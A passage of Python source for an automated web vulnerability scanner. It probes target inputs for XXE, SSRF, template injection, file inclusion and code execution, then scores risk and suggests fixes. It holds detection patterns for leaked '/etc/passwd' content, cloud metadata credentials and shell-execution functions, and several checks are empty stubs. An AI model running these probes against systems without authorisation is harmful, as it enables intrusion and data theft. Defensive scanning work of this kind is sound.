        content = response.get("content", "")

        # Look for file contents that XXE might have disclosed
        xxe_indicators = [
            "root:x:0:0:",  # /etc/passwd
            "127.0.0.1",    # hosts file
            "<?xml",        # XML processing
            "<!DOCTYPE",    # DTD processing
        ]

        return any(indicator in content for indicator in xxe_indicators)

    def _extract_xxe_evidence(self, response: Dict[str, Any]) -> str:
        """Extract evidence of XXE from response."""
        content = response.get("content", "")

        # Look for passwd file content
        if "root:x:0:0:" in content:
            return "XXE disclosed /etc/passwd file"

        # Look for hosts file content
        if "127.0.0.1" in content and "localhost" in content:
            return "XXE disclosed hosts file"

        return "XXE injection successful"

    async def _test_ssrf_vulnerabilities(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for SSRF vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        # Filter inputs that might be vulnerable to SSRF
        ssrf_inputs = [inp for inp in inputs if self._is_ssrf_candidate(inp)]

        if not ssrf_inputs:
            return

        self.logger.info(f"Testing {len(ssrf_inputs)} inputs for SSRF")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                console=None
            ) as progress:
                task = progress.add_task("Testing SSRF...", total=len(ssrf_inputs))

                for input_data in ssrf_inputs:
                    await self._test_input_ssrf(input_data)
                    progress.update(task, advance=1)
        else:
            for input_data in ssrf_inputs:
                await self._test_input_ssrf(input_data)

    def _is_ssrf_candidate(self, input_data: Dict[str, Any]) -> bool:
        """Check if input might be vulnerable to SSRF."""
        name = input_data.get("name", "").lower()
        classification = input_data.get("testing_classification", "")

        # Look for URL-related parameter names
        ssrf_indicators = ["url", "link", "uri", "redirect", "callback", "webhook",
                          "fetch", "proxy", "api", "endpoint"]

        return (any(indicator in name for indicator in ssrf_indicators) or
                classification == "url")

    async def _test_input_ssrf(self, input_data: Dict[str, Any]):
        """Test a single input for SSRF vulnerabilities."""
        for payload in self.ssrf_payloads:
            try:
                vulnerability = await self._test_ssrf_payload(input_data, payload)
                if vulnerability:
                    self.discovered_vulnerabilities.append(vulnerability)
                    self.stats["ssrf"] += 1
                    self.stats["vulnerabilities_found"] += 1
                    break
            except Exception as e:
                self.logger.debug(f"Error testing SSRF payload: {e}")
                self.stats["test_errors"] += 1

            self.stats["total_tests"] += 1

    async def _test_ssrf_payload(self, input_data: Dict[str, Any], payload: str) -> Optional[Dict[str, Any]]:
        """Test a specific SSRF payload."""
        try:
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            if self._analyze_ssrf_response(response, payload):
                return {
                    "type": "Server-Side Request Forgery (SSRF)",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "payload": payload,
                    "url": test_data["url"],
                    "evidence": self._extract_ssrf_evidence(response, payload),
                    "confidence": "Medium",
                    "impact": "Internal network access, cloud metadata access, port scanning",
                    "recommendation": "Validate and whitelist allowed URLs, disable unnecessary protocols"
                }
        except Exception as e:
            self.logger.debug(f"Error in SSRF payload test: {e}")

        return None

    def _analyze_ssrf_response(self, response: Dict[str, Any], payload: str) -> bool:
        """Analyze response for SSRF indicators."""
        content = response.get("content", "").lower()
        status_code = response.get("status_code", 0)

        # Look for internal service responses
        if "metadata" in payload:
            # AWS/GCP metadata service indicators
            metadata_indicators = ["instance-id", "ami-id", "security-groups", "iam/security-credentials"]
            if any(indicator in content for indicator in metadata_indicators):
                return True

        # Look for localhost/internal responses
        if "127.0.0.1" in payload or "localhost" in payload:
            if status_code == 200 and len(content) > 0:
                return True

        # Look for file protocol responses
        if payload.startswith("file://"):
            file_indicators = ["root:x:0:0:", "127.0.0.1", "localhost"]
            if any(indicator in content for indicator in file_indicators):
                return True

        return False

    def _extract_ssrf_evidence(self, response: Dict[str, Any], payload: str) -> str:
        """Extract evidence of SSRF from response."""
        content = response.get("content", "")

        if "metadata" in payload:
            return "SSRF accessed cloud metadata service"
        elif "127.0.0.1" in payload or "localhost" in payload:
            return "SSRF accessed localhost/internal service"
        elif payload.startswith("file://"):
            return "SSRF accessed local file system"

        return f"SSRF successful with payload: {payload}"

    async def _test_authentication_bypass(self, forms: List[Dict[str, Any]], show_progress: bool):
        """Test for authentication bypass vulnerabilities."""
        # This is a simplified implementation
        # In practice, you'd need more sophisticated testing
        pass

    async def _test_csrf_vulnerabilities(self, forms: List[Dict[str, Any]], show_progress: bool):
        """Test for CSRF vulnerabilities."""
        # This is a simplified implementation
        # In practice, you'd test for missing CSRF tokens
        pass

    async def _test_ajax_endpoints(self, endpoints: List[Dict[str, Any]], show_progress: bool):
        """Test AJAX endpoints for vulnerabilities."""
        # This is a simplified implementation
        # In practice, you'd test each endpoint with various payloads
        pass

    async def _verify_vulnerabilities(self, show_progress: bool):
        """Verify discovered vulnerabilities to reduce false positives."""
        if not self.discovered_vulnerabilities:
            return

        self.logger.info(f"Verifying {len(self.discovered_vulnerabilities)} vulnerabilities")

        verified_vulns = []
        for vuln in self.discovered_vulnerabilities:
            # Re-test with the same payload to confirm
            try:
                # This is a simplified verification
                # In practice, you'd implement more sophisticated verification
                verified_vulns.append(vuln)
            except Exception as e:
                self.logger.debug(f"Verification failed for {vuln['type']}: {e}")
                self.false_positives.append(vuln)

        self.discovered_vulnerabilities = verified_vulns
        self.stats["false_positives"] = len(self.false_positives)

    def _generate_results(self, target: str, duration: float) -> Dict[str, Any]:
        """
        Generate comprehensive vulnerability scan results.

        Args:
            target: Target URL
            duration: Scan duration

        Returns:
            Complete results dictionary
        """
        # Categorize vulnerabilities by type
        vuln_categories = {}
        for vuln in self.discovered_vulnerabilities:
            vuln_type = vuln.get("type", "Unknown")
            if vuln_type not in vuln_categories:
                vuln_categories[vuln_type] = []
            vuln_categories[vuln_type].append(vuln)

        # Calculate risk assessment
        risk_assessment = self._calculate_risk_assessment()

        results = {
            "target": target,
            "scan_duration": duration,
            "status": "completed",
            "scanner_config": {
                "max_payloads_per_test": self.max_payloads_per_test,
                "test_timeout": self.test_timeout,
                "test_depth": self.test_depth,
                "verification_enabled": self.verify_vulnerabilities
            },
            "statistics": self.stats,
            "results": {
                "vulnerabilities": self.discovered_vulnerabilities,
                "vulnerabilities_by_type": vuln_categories,
                "tested_inputs": self.tested_inputs,
                "false_positives": self.false_positives
            },
            "analysis": {
                "risk_assessment": risk_assessment,
                "vulnerability_distribution": self._get_vulnerability_distribution(),
                "severity_breakdown": self._get_severity_breakdown(),
                "recommendations": self._generate_security_recommendations()
            },
            "summary": {
                "total_vulnerabilities": len(self.discovered_vulnerabilities),
                "critical_vulnerabilities": len([v for v in self.discovered_vulnerabilities if v.get("severity") == "Critical"]),
                "high_vulnerabilities": len([v for v in self.discovered_vulnerabilities if v.get("severity") == "High"]),
                "medium_vulnerabilities": len([v for v in self.discovered_vulnerabilities if v.get("severity") == "Medium"]),
                "low_vulnerabilities": len([v for v in self.discovered_vulnerabilities if v.get("severity") == "Low"]),
                "test_coverage": f"{(self.stats['total_tests'] / max(1, self.stats['inputs_tested'])) * 100:.1f}%",
                "false_positive_rate": f"{(self.stats['false_positives'] / max(1, len(self.discovered_vulnerabilities) + self.stats['false_positives'])) * 100:.1f}%"
            }
        }

        return results

    def _calculate_risk_assessment(self) -> Dict[str, Any]:
        """Calculate overall risk assessment."""
        if not self.discovered_vulnerabilities:
            return {"overall_risk": "Low", "risk_score": 0}

        # Calculate risk score based on vulnerability severity
        risk_score = 0
        for vuln in self.discovered_vulnerabilities:
            severity = vuln.get("severity", "Low")
            if severity == "Critical":
                risk_score += 10
            elif severity == "High":
                risk_score += 7
            elif severity == "Medium":
                risk_score += 4
            elif severity == "Low":
                risk_score += 1

        # Determine overall risk level
        if risk_score >= 30:
            overall_risk = "Critical"
        elif risk_score >= 20:
            overall_risk = "High"
        elif risk_score >= 10:
            overall_risk = "Medium"
        else:
            overall_risk = "Low"

        return {
            "overall_risk": overall_risk,
            "risk_score": risk_score,
            "total_vulnerabilities": len(self.discovered_vulnerabilities)
        }

    def _get_vulnerability_distribution(self) -> Dict[str, int]:
        """Get distribution of vulnerabilities by type."""
        distribution = {}
        for vuln in self.discovered_vulnerabilities:
            vuln_type = vuln.get("type", "Unknown")
            distribution[vuln_type] = distribution.get(vuln_type, 0) + 1
        return distribution

    def _get_severity_breakdown(self) -> Dict[str, int]:
        """Get breakdown of vulnerabilities by severity."""
        breakdown = {"Critical": 0, "High": 0, "Medium": 0, "Low": 0}
        for vuln in self.discovered_vulnerabilities:
            severity = vuln.get("severity", "Low")
            breakdown[severity] = breakdown.get(severity, 0) + 1
        return breakdown

    def _generate_security_recommendations(self) -> List[str]:
        """Generate security recommendations based on findings."""
        recommendations = []

        vuln_types = set(vuln.get("type", "") for vuln in self.discovered_vulnerabilities)

        if any("SQL Injection" in vtype for vtype in vuln_types):
            recommendations.append("Implement parameterized queries and input validation to prevent SQL injection")

        if any("XSS" in vtype for vtype in vuln_types):
            recommendations.append("Implement proper output encoding and Content Security Policy (CSP)")

        if any("File Inclusion" in vtype for vtype in vuln_types):
            recommendations.append("Validate and sanitize file paths, use whitelist approach for file access")

        if any("Command Injection" in vtype for vtype in vuln_types):
            recommendations.append("Avoid system calls, use parameterized commands and input validation")

        if any("XXE" in vtype for vtype in vuln_types):
            recommendations.append("Disable external entity processing in XML parsers")

        if any("SSTI" in vtype or "Template Injection" in vtype for vtype in vuln_types):
            recommendations.append("Sanitize template input, use safe template rendering modes")

        if any("RCE" in vtype or "Remote Code Execution" in vtype for vtype in vuln_types):
            recommendations.append("Avoid dynamic code execution, use safe APIs and input validation")

        if any("SSRF" in vtype for vtype in vuln_types):
            recommendations.append("Validate and whitelist allowed URLs, disable unnecessary protocols")

        if not recommendations:
            recommendations.append("Continue regular security testing and code reviews")

        return recommendations

    async def _test_enhanced_xxe_injection(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Enhanced XXE injection testing with multiple payload types.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for XXE injection")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing XXE injection...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_xxe_injection(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_xxe_injection(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_xxe_injection(self, input_data: Dict[str, Any]):
        """
        Test a single input for XXE injection.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different XXE payload types
        for xxe_type, payloads in self.xxe_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_xxe_payload(input_data, payload, xxe_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["xxe"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"XXE injection found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing XXE payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_xxe_payload(self, input_data: Dict[str, Any], payload: str,
                               xxe_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific XXE payload.

        Args:
            input_data: Input data dictionary
            payload: XXE payload
            xxe_type: Type of XXE test

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request with XML content type
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Set appropriate content type for XML
            headers = {"Content-Type": "application/xml"}

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                headers=headers,
                timeout=self.test_timeout
            )

            # Analyze response for XXE indicators
            if self._analyze_xxe_response(response, payload, xxe_type):
                return {
                    "type": f"XXE Injection ({xxe_type})",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_xxe_evidence(response, xxe_type),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_xxe_confidence(response, xxe_type),
                    "impact": "File disclosure, SSRF, potential RCE",
                    "recommendation": "Disable external entity processing in XML parsers"
                }

        except Exception as e:
            self.logger.debug(f"Error in XXE payload test: {e}")

        return None

    def _analyze_xxe_response(self, response: Dict[str, Any], payload: str, xxe_type: str) -> bool:
        """
        Analyze response for XXE injection indicators.

        Args:
            response: HTTP response data
            payload: XXE payload used
            xxe_type: Type of XXE test

        Returns:
            True if XXE detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        content_lower = content.lower()

        # File read detection patterns
        if xxe_type in ["file_read_linux", "file_read_windows"]:
            file_indicators = [
                "root:x:", "daemon:x:", "bin:x:",  # /etc/passwd
                "127.0.0.1", "localhost",  # hosts file
                "[boot loader]", "[operating systems]",  # boot.ini
                "; for 16-bit app support", "[fonts]",  # win.ini
                "linux version", "gcc version"  # /proc/version
            ]

            if any(indicator in content_lower for indicator in file_indicators):
                return True

        # SSRF detection patterns
        elif xxe_type == "ssrf_detection":
            ssrf_indicators = [
                "ami-id", "instance-id", "local-hostname",  # AWS metadata
                "computemetadata", "metadata-flavor",  # Google metadata
                "server:", "apache", "nginx"  # Local server responses
            ]

            if any(indicator in content_lower for indicator in ssrf_indicators):
                return True

        # PHP wrapper detection
        elif xxe_type == "php_wrappers":
            php_indicators = [
                "<?php", "pdo_mysql", "root:x:", "cm9vdDp4"  # Base64 encoded content
            ]

            if any(indicator in content_lower for indicator in php_indicators):
                return True

        return False

    def _extract_xxe_evidence(self, response: Dict[str, Any], xxe_type: str) -> str:
        """Extract evidence of XXE from response."""
        content = response.get("content", "")

        # Extract relevant portions based on XXE type
        if xxe_type in ["file_read_linux", "file_read_windows"]:
            # Look for file content patterns
            lines = content.split('\n')[:10]  # First 10 lines
            return '\n'.join(lines)

        return f"XXE response indicates {xxe_type} vulnerability"

    def _calculate_xxe_confidence(self, response: Dict[str, Any], xxe_type: str) -> str:
        """Calculate confidence level for XXE detection."""
        content = response.get("content", "").lower()

        # High confidence patterns
        high_confidence_patterns = {
            "file_read_linux": ["root:x:", "daemon:x:", "bin:x:"],
            "file_read_windows": ["[boot loader]", "; for 16-bit app support"],
            "ssrf_detection": ["ami-id", "instance-id", "computemetadata"],
            "php_wrappers": ["<?php", "pdo_mysql"]
        }

        patterns = high_confidence_patterns.get(xxe_type, [])
        if any(pattern in content for pattern in patterns):
            return "High"

        # Medium confidence for any file-like content
        if len(content) > 100 and any(char in content for char in ['\n', '\r', '\t']):
            return "Medium"

        return "Low"

    async def _test_ssti_vulnerabilities(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Test for Server-Side Template Injection vulnerabilities.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for SSTI")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing SSTI...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_ssti(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_ssti(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_ssti(self, input_data: Dict[str, Any]):
        """
        Test a single input for SSTI vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different template engines
        for engine_type, payloads in self.ssti_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_ssti_payload(input_data, payload, engine_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["ssti"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"SSTI found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing SSTI payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_ssti_payload(self, input_data: Dict[str, Any], payload: str,
                                engine_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific SSTI payload.

        Args:
            input_data: Input data dictionary
            payload: SSTI payload
            engine_type: Template engine type

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            # Analyze response for SSTI indicators
            if self._analyze_ssti_response(response, payload, engine_type):
                return {
                    "type": f"Server-Side Template Injection ({engine_type})",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_ssti_evidence(response, payload, engine_type),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_ssti_confidence(response, payload, engine_type),
                    "impact": "Remote code execution, information disclosure",
                    "recommendation": "Sanitize user input, use safe template rendering"
                }

        except Exception as e:
            self.logger.debug(f"Error in SSTI payload test: {e}")

        return None

    def _analyze_ssti_response(self, response: Dict[str, Any], payload: str, engine_type: str) -> bool:
        """
        Analyze response for SSTI indicators.

        Args:
            response: HTTP response data
            payload: SSTI payload used
            engine_type: Template engine type

        Returns:
            True if SSTI detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        # Mathematical expression evaluation detection
        if "7*7" in payload or "7*'7'" in payload:
            if "49" in content:
                return True
            if "7777777" in content:  # 7*'7' result
                return True

        # Template-specific detection
        if engine_type == "jinja2":
            jinja_indicators = [
                "werkzeug", "jinja2", "flask", "config", "request.environ",
                "__class__", "__mro__", "__subclasses__", "__globals__"
            ]
            if any(indicator in content.lower() for indicator in jinja_indicators):
                return True

        elif engine_type == "twig":
            twig_indicators = [
                "_self", "twig_", "symfony", "getextension", "tokenparser"
            ]
            if any(indicator in content.lower() for indicator in twig_indicators):
                return True

        elif engine_type == "smarty":
            smarty_indicators = [
                "smarty", "version", "{php}", "writeFile", "passthru"
            ]
            if any(indicator in content.lower() for indicator in smarty_indicators):
                return True

        elif engine_type == "freemarker":
            freemarker_indicators = [
                "freemarker", "getclass", "protectiondomain", "codesource"
            ]
            if any(indicator in content.lower() for indicator in freemarker_indicators):
                return True

        elif engine_type == "velocity":
            velocity_indicators = [
                "java.lang.runtime", "java.lang.character", "getruntime", "exec"
            ]
            if any(indicator in content.lower() for indicator in velocity_indicators):
                return True

        return False

    def _extract_ssti_evidence(self, response: Dict[str, Any], payload: str, engine_type: str) -> str:
        """Extract evidence of SSTI from response."""
        content = response.get("content", "")

        # Look for mathematical evaluation results
        if "49" in content and ("7*7" in payload):
            return "Mathematical expression evaluated: 7*7 = 49"

        if "7777777" in content and ("7*'7'" in payload):
            return "String multiplication evaluated: 7*'7' = 7777777"

        # Extract template engine specific indicators
        content_lines = content.split('\n')[:5]  # First 5 lines
        return '\n'.join(content_lines)

    def _calculate_ssti_confidence(self, response: Dict[str, Any], payload: str, engine_type: str) -> str:
        """Calculate confidence level for SSTI detection."""
        content = response.get("content", "")

        # High confidence for mathematical evaluation
        if ("49" in content and "7*7" in payload) or ("7777777" in content and "7*'7'" in payload):
            return "High"

        # Medium confidence for template engine indicators
        engine_indicators = {
            "jinja2": ["werkzeug", "jinja2", "flask"],
            "twig": ["_self", "twig_", "symfony"],
            "smarty": ["smarty", "version"],
            "freemarker": ["freemarker", "getclass"],
            "velocity": ["java.lang.runtime", "getruntime"]
        }

        indicators = engine_indicators.get(engine_type, [])
        if any(indicator in content.lower() for indicator in indicators):
            return "Medium"

        return "Low"

    async def _test_enhanced_file_inclusion(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Enhanced file inclusion vulnerability testing.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for file inclusion")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing file inclusion...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_enhanced_file_inclusion(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_enhanced_file_inclusion(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_enhanced_file_inclusion(self, input_data: Dict[str, Any]):
        """
        Test a single input for enhanced file inclusion vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different file inclusion types
        for inclusion_type, payloads in self.file_inclusion_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_file_inclusion_payload(input_data, payload, inclusion_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["file_inclusion"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"File inclusion found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing file inclusion payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_file_inclusion_payload(self, input_data: Dict[str, Any], payload: str,
                                         inclusion_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific file inclusion payload.

        Args:
            input_data: Input data dictionary
            payload: File inclusion payload
            inclusion_type: Type of inclusion test

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            # Analyze response for file inclusion indicators
            if self._analyze_file_inclusion_response(response, payload, inclusion_type):
                return {
                    "type": f"File Inclusion ({inclusion_type})",
                    "severity": "High",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_file_inclusion_evidence(response, inclusion_type),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_file_inclusion_confidence(response, inclusion_type),
                    "impact": "File disclosure, potential code execution",
                    "recommendation": "Validate file paths, use whitelist approach"
                }

        except Exception as e:
            self.logger.debug(f"Error in file inclusion payload test: {e}")

        return None

    def _analyze_file_inclusion_response(self, response: Dict[str, Any], payload: str, inclusion_type: str) -> bool:
        """
        Analyze response for file inclusion indicators.

        Args:
            response: HTTP response data
            payload: File inclusion payload used
            inclusion_type: Type of inclusion test

        Returns:
            True if file inclusion detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        content_lower = content.lower()

        # LFI Linux detection
        if inclusion_type == "lfi_linux":
            linux_indicators = [
                "root:x:", "daemon:x:", "bin:x:", "sys:x:",  # /etc/passwd
                "127.0.0.1", "localhost", "::1",  # /etc/hosts
                "linux version", "gcc version",  # /proc/version
                "ubuntu", "debian", "centos", "redhat"  # /etc/issue
            ]
            if any(indicator in content_lower for indicator in linux_indicators):
                return True

        # LFI Windows detection
        elif inclusion_type == "lfi_windows":
            windows_indicators = [
                "[boot loader]", "[operating systems]",  # boot.ini
                "; for 16-bit app support", "[fonts]",  # win.ini
                "127.0.0.1", "localhost",  # hosts
                "[version]", "signature"  # system.ini
            ]
            if any(indicator in content_lower for indicator in windows_indicators):
                return True

        # RFI detection
        elif inclusion_type == "rfi":
            rfi_indicators = [
                "<?php", "<?=", "system(", "exec(", "shell_exec(",
                "passthru(", "eval(", "base64_decode("
            ]
            if any(indicator in content_lower for indicator in rfi_indicators):
                return True

        # Log poisoning detection
        elif inclusion_type == "log_poisoning":
            log_indicators = [
                "access_log", "error_log", "apache", "nginx",
                "get /", "post /", "user-agent:", "referer:"
            ]
            if any(indicator in content_lower for indicator in log_indicators):
                return True

        return False

    def _extract_file_inclusion_evidence(self, response: Dict[str, Any], inclusion_type: str) -> str:
        """Extract evidence of file inclusion from response."""
        content = response.get("content", "")

        # Extract first few lines for evidence
        lines = content.split('\n')[:10]
        evidence_lines = [line.strip() for line in lines if line.strip()][:5]

        return '\n'.join(evidence_lines) if evidence_lines else "File inclusion detected"

    def _calculate_file_inclusion_confidence(self, response: Dict[str, Any], inclusion_type: str) -> str:
        """Calculate confidence level for file inclusion detection."""
        content = response.get("content", "").lower()

        # High confidence patterns
        high_confidence_patterns = {
            "lfi_linux": ["root:x:", "daemon:x:", "bin:x:"],
            "lfi_windows": ["[boot loader]", "; for 16-bit app support"],
            "rfi": ["<?php", "system(", "exec("],
            "log_poisoning": ["access_log", "error_log", "get /"]
        }

        patterns = high_confidence_patterns.get(inclusion_type, [])
        if any(pattern in content for pattern in patterns):
            return "High"

        # Medium confidence for file-like content
        if len(content) > 50 and ('\n' in content or '\r' in content):
            return "Medium"

        return "Low"

    async def _test_enhanced_rce_vulnerabilities(self, inputs: List[Dict[str, Any]], show_progress: bool):
        """
        Enhanced Remote Code Execution vulnerability testing.

        Args:
            inputs: List of input points to test
            show_progress: Whether to show progress
        """
        if not inputs:
            return

        self.logger.info(f"Testing {len(inputs)} inputs for RCE")

        if show_progress:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                refresh_per_second=4,
                transient=True
            ) as progress:
                task = progress.add_task("Testing RCE...", total=len(inputs))

                for input_data in inputs:
                    await self._test_input_enhanced_rce(input_data)
                    progress.update(task, advance=1)

                    if self.delay_between_tests > 0:
                        await asyncio.sleep(self.delay_between_tests)
        else:
            for input_data in inputs:
                await self._test_input_enhanced_rce(input_data)
                if self.delay_between_tests > 0:
                    await asyncio.sleep(self.delay_between_tests)

    async def _test_input_enhanced_rce(self, input_data: Dict[str, Any]):
        """
        Test a single input for enhanced RCE vulnerabilities.

        Args:
            input_data: Input data dictionary
        """
        input_name = input_data.get("name", "")
        if not input_name:
            return

        # Test different RCE types
        for rce_type, payloads in self.rce_payloads.items():
            for payload in payloads[:self.max_payloads_per_test]:
                try:
                    vulnerability = await self._test_rce_payload(input_data, payload, rce_type)
                    if vulnerability:
                        self.discovered_vulnerabilities.append(vulnerability)
                        self.stats["rce"] += 1
                        self.stats["vulnerabilities_found"] += 1

                        self.logger.debug(f"RCE found: {vulnerability['type']} in {input_name}")
                        break

                except Exception as e:
                    self.logger.debug(f"Error testing RCE payload on {input_name}: {e}")
                    self.stats["test_errors"] += 1

                self.stats["total_tests"] += 1

    async def _test_rce_payload(self, input_data: Dict[str, Any], payload: str,
                               rce_type: str) -> Optional[Dict[str, Any]]:
        """
        Test a specific RCE payload.

        Args:
            input_data: Input data dictionary
            payload: RCE payload
            rce_type: Type of RCE test

        Returns:
            Vulnerability data if found, None otherwise
        """
        try:
            # Prepare the test request
            test_data = await self._prepare_test_request(input_data, payload)
            if not test_data:
                return None

            # Send the test request
            response = await self.http_client.request(
                method=test_data["method"],
                url=test_data["url"],
                data=test_data.get("data"),
                params=test_data.get("params"),
                timeout=self.test_timeout
            )

            # Analyze response for RCE indicators
            if self._analyze_rce_response(response, payload, rce_type):
                return {
                    "type": f"Remote Code Execution ({rce_type})",
                    "severity": "Critical",
                    "input_name": input_data.get("name"),
                    "input_type": input_data.get("type"),
                    "payload": payload,
                    "url": test_data["url"],
                    "method": test_data["method"],
                    "parameter": input_data.get("name"),
                    "evidence": self._extract_rce_evidence(response, rce_type),
                    "status_code": response.get("status_code"),
                    "confidence": self._calculate_rce_confidence(response, rce_type),
                    "impact": "Complete system compromise, data theft",
                    "recommendation": "Sanitize input, avoid system calls"
                }

        except Exception as e:
            self.logger.debug(f"Error in RCE payload test: {e}")

        return None

    def _analyze_rce_response(self, response: Dict[str, Any], payload: str, rce_type: str) -> bool:
        """
        Analyze response for RCE indicators.

        Args:
            response: HTTP response data
            payload: RCE payload used
            rce_type: Type of RCE test

        Returns:
            True if RCE detected
        """
        content = response.get("content", "")
        status_code = response.get("status_code", 0)

        if status_code != 200:
            return False

        content_lower = content.lower()

        # Command injection detection
        if rce_type in ["command_injection_unix", "command_injection_windows"]:
            command_indicators = [
                "uid=", "gid=", "groups=",  # id command output
                "root", "administrator", "system",  # whoami output
